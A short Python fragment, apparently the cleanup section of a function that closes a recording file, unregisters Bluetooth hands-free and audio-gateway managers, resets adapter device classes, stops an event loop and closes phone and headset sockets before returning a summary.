        if rec_fh is not None:
            try:
                rec_fh.close()
            except Exception:  # noqa: BLE001
                pass
        for mgr in (hf_mgr, ag_mgr):
            try:
                mgr.unregister()
            except Exception:  # noqa: BLE001
                pass
        for a in adps:
            try:
                a.set_class_value(0x000104)   # revert to Computer default
            except Exception:  # noqa: BLE001
                pass
        if loop is not None:
            try:
                loop.quit()
            except Exception:  # noqa: BLE001
                pass
        for s in (st["phone_sock"], st["headset_sock"]):
            try:
                if s is not None:
                    s.close()
            except Exception:  # noqa: BLE001
                pass
    return summary
